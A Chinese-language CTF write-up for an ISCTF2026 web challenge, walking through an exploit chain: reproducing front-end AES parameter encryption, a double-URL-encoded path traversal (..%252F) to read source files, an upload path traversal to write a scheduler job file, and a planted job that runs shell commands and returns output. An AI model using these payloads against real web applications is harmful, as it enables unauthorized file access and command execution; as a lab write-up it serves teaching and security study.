# ISCTF2026 · 蓝鲨大学新闻网 WriteUp

> Web · medium · 出题人：wwh  
> 核心：前端 AES 参数复现 + 双重 URL 编码任意文件读 + 上传路径穿越任意文件写 + 用户态定时任务滥用

---

## 0. 先看结论

整道题的利用链是：

```mermaid
flowchart LR
A[双重编码绕过 getImg 检查] --> B[读取 app.py 与 scheduler.log]
B --> C[定位 /opt/scheduler.sh 和任务目录]
D[用 AES 加密 path/data] --> E[上传路径穿越写入任务文件]
C --> E
E --> F[调度器每分钟执行命令]
F --> G[命令结果写入 uploads]
G --> H[通过 getImg 读取结果]
```

一句话概括：

> 前端把上传路径加密了，但明文路径由我们控制；上传接口允许 `../` 逃逸，读取接口在检查之后又解码一次。于是先读源码找到调度器和任务目录，再写一个调度任务，让调度器把 flag 结果输出到可访问目录。

---

## 1. 题目给出的线索

题目描述说：

> 运维发现定时任务被人动过手脚。

页面上有两个入口：

- `/`：首页，页脚显示「定时任务已执行 N 次」，数字每分钟增加。
- `/report`：报料页面，可以提交图片或文字。

![报料页面](trace/report.png)

因此最开始的目标是：

1. 找到上传接口如何工作；
2. 找到有没有任意文件读写；
3. 找出「定时任务」在服务器上的具体位置和规则。

---

## 2. 前端参数：先弄清楚 AES 加密

页面源码里能看到上传统一走：

```http
POST /portal/public/file/imageUploadBase64
Content-Type: application/x-www-form-urlencoded

path=<加密后的路径>&data=<加密后的内容>
```

相关前端文件：

- `/portal/static/vendor/aes.js`
- `/portal/static/portal-crypto.js`

`portal-crypto.js` 给出关键配置：

```js
var UPLOAD_CRYPTO = {
    algorithm: "AES",
    mode: "ECB",
    padding: "PKCS7",
    keyBase64: "UDBydGFsVXBsb2FkS2V5MQ==",  // P0rtalUploadKey1
    outputEncoding: "base64"
};
```

所以这里的 AES 不是用来防止我们上传的“魔法”，只是把参数包了一层：

```js
AESECB.encryptBase64('../scheduler.d/a', 'UDBydGFsVXBsb2FkS2V5MQ==')
```

注意：

- 这是加密，不是 URL 编码；
- 但仍需要按表单规则做 URL 编码；
- 如果密文中有 `+`，写入 form body 时要改成 `%2B`，否则会被当成空格。

上传请求包：

![上传请求包](trace/request.png)

抓包可以确定上传根目录是：

```text
/tmp/portal/uploads/
```

---

## 3. 漏洞一：getImg 的二次 URL 解码

读取接口是：

```http
GET /portal/public/file/getImg?path=<明文相对路径>
```

服务端逻辑大概是：

```python
raw = request.args.get("path", "")
if "../" in raw:
    abort(403)

path = unquote(raw)
fullpath = UPLOAD_ROOT + path
```

问题在于：**先检查，后解码**。

传输过程如下：

```text
客户端发送：..%252F
Werkzeug 解码一次：..%2F        # 不含字面 "../"，绕过 403
服务端 unquote 一次：../         # 形成目录穿越
```

所以 `/` 要写成 `%252F`。例如读取源码：

```text
/portal/public/file/getImg?path=..%252F..%252F..%252Fapp%252Fapp.py
```

单层编码会被拦：

![单层编码被禁止](trace/url.png)

双重编码成功：

![目录穿越读取 app.py](trace/路径穿越.png)

这一步的价值是读源码，而不是直接拿 flag。源码告诉我们：

- 上传根目录；
- 调度器日志路径；
- 路径检查和写入逻辑。

---

## 4. 漏洞二：上传路径穿越

上传接口的逻辑大意是：

```python
if under_upload_root(path):
    reason = validate_report_submission(path, content)

fullpath = UPLOAD_ROOT + path
with open(fullpath, "wb") as f:
    f.write(content)
```

重点：

- 内容白名单只在路径仍位于上传根目录内时才执行；
- 一旦 `path` 带 `../` 逃出上传根目录，白名单就被跳过；
- 最终路径仍然直接拼接并写入。

上传根目录：

```text
/tmp/portal/uploads/
```

那么：

```text
../scheduler.d/a
```

实际落点就是：

```text
/tmp/portal/scheduler.d/a
```

这就是“任意文件写”的关键。

---

## 5. 定位定时任务

源码中出现调度器日志：

```python
SCHEDULER_LOG = os.environ.get(
    "PORTAL_SCHEDULER_LOG",
    "/var/portal/scheduler.log"
)
```

但本题部署时路径被环境变量改到了 `/tmp/portal/`。日志内容类似：

```text
run 2026-12-14T16:07:01Z uid=10001 scheduler=/opt/scheduler.sh dir=/tmp/portal/scheduler.d jobs=/tmp/portal/jobs
run 2026-12-14T16:08:01Z uid=10001 scheduler=/opt/scheduler.sh dir=/tmp/portal/scheduler.d jobs=/tmp/portal/jobs
```

从日志能直接得到三个信息：

- 调度脚本：`/opt/scheduler.sh`
- 任务目录：`/tmp/portal/scheduler.d`
- 执行身份：`uid=10001`

继续读 `/opt/scheduler.sh`，关键规则是：

```sh
for f in "$DIR"/*; do
    [ -f "$f" ] || continue
    base=${f##*/}
    case "$base" in
        *.*) continue ;;
    esac

    IFS=$(printf ' \t') read -r f_min f_hour f_dom f_mon f_dow f_user cmd
    /bin/sh -c "$cmd"
done
```

因此任务文件必须满足：

1. 文件名不能带点，例如 `a` 可以，`a.sh` 会被跳过；
2. 每行是 6 个时间/用户字段加命令；
3. 命令由 `/bin/sh -c` 执行；
4. 末行要有换行符；
5. 调度器每分钟执行一次。

任务格式：

```text
分 时 日 月 周 用户 命令
```

---

## 6. 完整利用

### 6.1 构造任务内容

目标是列出 `/tmp/portal/`，并在其中搜索 flag 相关信息，把结果写到 uploads：

```text
* * * * * root ls -la /tmp/portal/ > /tmp/portal/uploads/out.txt 2>&1 ; grep -r "flag" /tmp/portal/ >> /tmp/portal/uploads/out.txt 2>&1\n
```

注意：

- 前五个 `*` 是时间字段；
- 第六个字段 `root` 是 cron.d 风格里的用户字段；
- 第七部分才是真正执行的命令；
- 结尾必须有 `\n`；
- 使用 `;` 连接两条命令，保证第一条无论成功失败，第二条都会执行；
- `>` 覆盖写入，`>>` 追加写入，因此两个结果会合并到同一个 `out.txt`。

### 6.2 加密并上传

在浏览器控制台调用前端已有的加密函数：

```js
AESECB.encryptBase64(
  '* * * * * root ls -la /tmp/portal/ > /tmp/portal/uploads/out.txt 2>&1 ; grep -r "flag" /tmp/portal/ >> /tmp/portal/uploads/out.txt 2>&1\n',
  'UDBydGFsVXBsb2FkS2V5MQ=='
)
```

控制台加密：

![控制台加密](trace/encrypt.png)

路径也要加密：

```js
AESECB.encryptBase64(
  '../scheduler.d/a',
  'UDBydGFsVXBsb2FkS2V5MQ=='
)
```

然后发送：

![发送 payload](trace/payload.png)

关键点：

- `../scheduler.d/a` 只有一个 `../`；
- 上传根目录是 `/tmp/portal/uploads/`；
- 上一级就是 `/tmp/portal/`；
- 再进入 `scheduler.d/a`，正好命中调度目录。

### 6.3 等待并读取结果

等待一个调度周期，最多约 60 秒，然后访问：

```text
/portal/public/file/getImg?path=out.txt
```

即可读取命令输出和 flag：

![获取 flag](trace/flag.png)

---

## 7. 为什么这里能读到 flag

Web 服务进程本身没有直接得到 flag 路径，但调度器会周期性读取任务目录并执行命令。

上传接口又允许我们绕过根目录限制，把任务写进这个目录。

所以真正被滥用的不是“会执行 shell”这一点本身，而是：

```text
可写任务目录 + 调度器自动执行 = 定时任意命令执行
```

命令以调度器的身份运行，能够访问 Web 用户可见范围内的目标文件；再把结果写入 uploads，就能通过原本的文件读取接口拿回结果。

---

## 8. 考察的知识点

- 前端 AES 加密参数的识别与复现
- URL 编码与 AES 加密的区别
- form-urlencoded 中 `+` 需要写成 `%2B`
- 检查顺序错误导致的二次 URL 解码绕过
- 路径穿越导致任意文件读
- 上传校验与最终写入路径不一致导致任意文件写
- cron.d 风格任务文件格式
- 用户态定时任务的执行机制
- Shell 重定向 `>`、`>>` 与 `;`
- 借助计划任务实现任意命令执行与结果回传

---

## 9. 常见坑

1. **误以为要写 `/etc/cron.d/`。**  
   本题实际调度目录来自日志，是 `/tmp/portal/scheduler.d/`。

2. **任务文件名写成 `a.sh`。**  
   `scheduler.sh` 会跳过文件名中带点的文件。

3. **路径穿越层级写错。**  
   `../scheduler.d/a` 才会在 `/tmp/portal/` 下；`../../scheduler.d/a` 会跑到 `/tmp/` 下。

4. **只用单层 `%2F`。**  
   `getImg` 会再解码一次，必须用 `%252F`。

5. **任务最后没有换行。**  
   调度脚本用 `read` 逐行读取，末行没有换行会被跳过。

6. **表单里直接写裸 `+`。**  
   表单解码后 `+` 会变成空格，密文会解密失败。

---

## 10. 文件说明

```text
web/ISCTF2026/蓝鲨大学新闻网/
├─ originals/            # 读到的源码
|  ├─ app.py
|  └─ scheduler.sh
├─ trace/                # 解题过程截图
│  ├─ report.png
│  ├─ request.png
│  ├─ url.png
│  ├─ 路径穿越.png
│  ├─ encrypt.png
│  ├─ payload.png
│  └─ flag.png
├─ AI-wp.md
├─ README.md
└─ wp.md                 # 本文主要 WriteUp
```
